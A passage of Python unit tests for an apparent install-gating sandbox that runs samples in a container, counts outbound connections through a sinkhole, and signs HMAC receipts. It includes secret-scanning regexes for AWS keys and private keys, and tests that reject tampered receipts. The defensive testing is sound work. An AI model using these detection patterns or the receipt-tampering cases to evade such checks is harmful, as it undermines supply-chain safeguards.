            self.assertNotIn("os.system(", text, path.name)

    def test_repo_has_no_personal_or_secret_material(self):
        import re
        patterns = (
            re.compile(r"[A-Za-z0-9._%+-]+@gmail\.com", re.I),
            re.compile(r"\bAKIA[0-9A-Z]{16}\b"),
            re.compile(r"BEGIN OPENSSH PRIVATE KEY\s+[A-Za-z0-9+/=]{20}"),
        )
        # sha256 of an account local-part. The plaintext is not stored in this tree.
        forbidden = "94a17b86e3b9fb467a5f2fc1502f393fba28e6e82b23c0862aee9a261f8788bf"
        for path in ROOT.rglob("*"):
            if not path.is_file() or ".git" in path.parts or "__pycache__" in path.parts:
                continue
            if path.suffix.lower() in {".png", ".zip", ".whl"}:
                continue
            try:
                text = path.read_text(encoding="utf-8")
            except (UnicodeDecodeError, OSError):
                continue
            for pattern in patterns:
                self.assertIsNone(pattern.search(text), f"{path} matched {pattern.pattern}")
            for token in re.findall(r"[A-Za-z0-9._%+-]{6,}", text):
                digest = hashlib.sha256(token.encode("utf-8")).hexdigest()
                self.assertNotEqual(digest, forbidden, path)


class ModeBits(unittest.TestCase):
    def test_cleanup_removes_a_directory_the_sample_made_unwritable(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = _write(Path(tmp), "lock.py", "print('hi')\n")
            pinned = pin_path(path)
            locked = Path(pinned.staged_dir) / "locked"
            locked.mkdir()
            (locked / "note.txt").write_text("x\n", encoding="utf-8")
            os.chmod(locked, 0)
            root = pinned._tmp.name
            try:
                pinned.cleanup()
            finally:
                if os.path.isdir(locked):
                    os.chmod(locked, 0o700)
            self.assertFalse(os.path.exists(root))

    def test_cleanup_failure_does_not_drop_the_verdict(self):
        def boom(path: str) -> None:
            raise PermissionError(path)

        with patch("virgil_gate.install_pin._remove_tree", boom):
            result = _check(SAMPLES / "harmless_hello.py", runner=MemoryRunner(isolation="container"))
        self.assertEqual(result["status"], "BLOCKED")
        self.assertEqual(result["code"], "MONITOR_UNTRUSTED")

    def test_pinned_copy_is_a_regular_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = _write(Path(tmp), "hello.py", "print('hi')\n")
            pinned = pin_path(path)
            try:
                staged = Path(pinned.staged_dir) / "hello.py"
                self.assertTrue(stat.S_ISREG(staged.lstat().st_mode))
                self.assertFalse(staged.is_symlink())
            finally:
                pinned.cleanup()


class SinkholeLog(unittest.TestCase):
    def test_a_finished_log_needs_counters_and_a_flush(self):
        from virgil_gate.install_sandbox import parse_sinkhole_log

        nonce = "ab" * 16
        ready = json.dumps({"event": "ready", "nonce": nonce})
        clean = json.dumps({"event": "counters", "nonce": nonce, "v4": 0, "v6": 0})
        dirty = json.dumps({"event": "counters", "nonce": nonce, "v4": 2, "v6": 0})
        flush = json.dumps({"event": "flush", "nonce": nonce})
        ok_ready, ok_attempts, ok_error, ok_ipv6 = parse_sinkhole_log("\n".join([ready, clean, flush]), nonce, final=True)
        self.assertTrue(ok_ready)
        self.assertFalse(ok_attempts)
        self.assertFalse(ok_error)
        self.assertEqual(ok_ipv6, "unobservable")
        _ready, attempts, error, _ipv6 = parse_sinkhole_log("\n".join([ready, dirty, flush]), nonce, final=True)
        self.assertTrue(attempts)
        self.assertFalse(error)
        _ready, _attempts, missing, _ipv6 = parse_sinkhole_log(ready, nonce, final=True)
        self.assertTrue(missing)
        waiting, _attempts, not_yet, _ipv6 = parse_sinkhole_log(ready, nonce, final=False)
        self.assertTrue(waiting)
        self.assertFalse(not_yet)

    def test_dummy0_disables_address_generation_before_it_comes_up(self):
        import virgil_gate.sinkhole as sinkhole

        calls: list[list[str]] = []

        def fake_run(argv: list[str]) -> str:
            calls.append(list(argv))
            return ""

        with patch.object(sinkhole, "_run", fake_run), patch.object(sinkhole, "_ipv6_state", return_value="on"):
            sinkhole._setup_network()
        none = ["ip", "link", "set", "dummy0", "addrgenmode", "none"]
        up = ["ip", "link", "set", "dummy0", "up"]
        self.assertIn(none, calls)
        self.assertLess(calls.index(none), calls.index(up))
        for state in ("disabled", "unobservable"):
            calls.clear()
            with patch.object(sinkhole, "_run", fake_run), patch.object(sinkhole, "_ipv6_state", return_value=state):
                sinkhole._setup_network()
            self.assertNotIn(none, calls, state)
            self.assertIn(up, calls, state)

    def test_disabled_or_unobservable_ipv6_is_not_attested(self):
        from virgil_gate.install_sandbox import DockerRunner

        nonce = "ab" * 16
        for state in ("disabled", "unobservable"):
            runner = DockerRunner()
            obs = {
                "exit_code": 0,
                "timed_out": False,
                "canary_ok": True,
                "artifact_mutated": False,
                "dropped_findings": [],
                "files_outside_workdir": [],
                "persistence": [],
            }
            with patch("virgil_gate.install_sandbox._docker_stop"), patch(
                "virgil_gate.install_sandbox._read_sinkhole",
                return_value=(True, [], False, state),
            ):
                runner._judge_sinkhole(obs, "sink", nonce, 0, False)
            self.assertFalse(runner.host_attested, state)
            self.assertEqual(runner.ipv6_state, state)
        attested = DockerRunner()
        obs = {
            "exit_code": 0,
            "timed_out": False,
            "canary_ok": True,
            "artifact_mutated": False,
            "dropped_findings": [],
            "files_outside_workdir": [],
            "persistence": [],
        }
        with patch("virgil_gate.install_sandbox._docker_stop"), patch(
            "virgil_gate.install_sandbox._read_sinkhole",
            return_value=(True, [], False, "on"),
        ):
            attested._judge_sinkhole(obs, "sink", nonce, 0, False)
        self.assertTrue(attested.host_attested)
        self.assertEqual(attested.ipv6_state, "on")


class Ipv6Receipt(unittest.TestCase):
    def test_disabled_ipv6_is_signed_and_is_not_a_pass(self):
        class Disabled(MemoryRunner):
            def __init__(self) -> None:
                super().__init__(isolation="container")
                self.host_attested = True
                self.ipv6_state = "disabled"

        result = _check(SAMPLES / "harmless_hello.py", runner=Disabled())
        self.assertNotEqual(result["status"], "STAGED")
        self.assertEqual(result["code"], "MONITOR_UNTRUSTED")
        self.assertEqual(result["sandbox"]["ipv6"], "disabled")
        self.assertIs(result["sandbox"]["host_attested"], False)
        receipt = result["receipt"]
        self.assertEqual(receipt["sandbox"]["ipv6"], "disabled")
        self.assertIs(receipt["sandbox"]["host_attested"], False)
        self.assertEqual(receipt["verdict"], "FAIL")

        class Hidden(MemoryRunner):
            def __init__(self) -> None:
                super().__init__(isolation="container")
                self.host_attested = True
                self.ipv6_state = "unobservable"

        hidden = _check(SAMPLES / "harmless_hello.py", runner=Hidden())
        self.assertEqual(hidden["code"], "MONITOR_UNTRUSTED")
        self.assertEqual(hidden["receipt"]["sandbox"]["ipv6"], "unobservable")
        self.assertIs(hidden["receipt"]["sandbox"]["host_attested"], False)

        class Observed(MemoryRunner):
            def __init__(self) -> None:
                super().__init__(isolation="container")
                self.host_attested = True
                self.ipv6_state = "on"

        passed = _check(SAMPLES / "harmless_hello.py", runner=Observed())
        self.assertEqual(passed["status"], "STAGED")
        self.assertEqual(passed["code"], "PASS")
        self.assertEqual(passed["receipt"]["sandbox"]["ipv6"], "on")
        claimed = json.loads(json.dumps(passed["receipt"]))
        claimed["sandbox"]["ipv6"] = "disabled"
        resigned = sign_receipt(claimed, KEY)
        rejected = verify_install(
            artifact=str(SAMPLES / "harmless_hello.py"),
            receipt=resigned,
            as_of=AS_OF,
            hmac_key=KEY,
            require_ack=False,
            require_container=True,
            allow_clock_override=True,
        )
        self.assertEqual(rejected["code"], "NOT_ATTESTED")

        class Omitted(MemoryRunner):
            def __init__(self) -> None:
                super().__init__(isolation="container")
                self.host_attested = True

        omitted = _check(SAMPLES / "harmless_hello.py", runner=Omitted())
        self.assertEqual(omitted["code"], "MONITOR_UNTRUSTED")
        self.assertEqual(omitted["receipt"]["sandbox"]["ipv6"], "unobservable")
        self.assertIs(omitted["receipt"]["sandbox"]["host_attested"], False)
        stripped = json.loads(json.dumps(passed["receipt"]))
        del stripped["sandbox"]["ipv6"]
        missing = verify_install(
            artifact=str(SAMPLES / "harmless_hello.py"),
            receipt=sign_receipt(stripped, KEY),
            as_of=AS_OF,
            hmac_key=KEY,
            require_ack=False,
            require_container=True,
            allow_clock_override=True,
        )
        self.assertEqual(missing["code"], "NOT_ATTESTED")


if __name__ == "__main__":
    unittest.main()
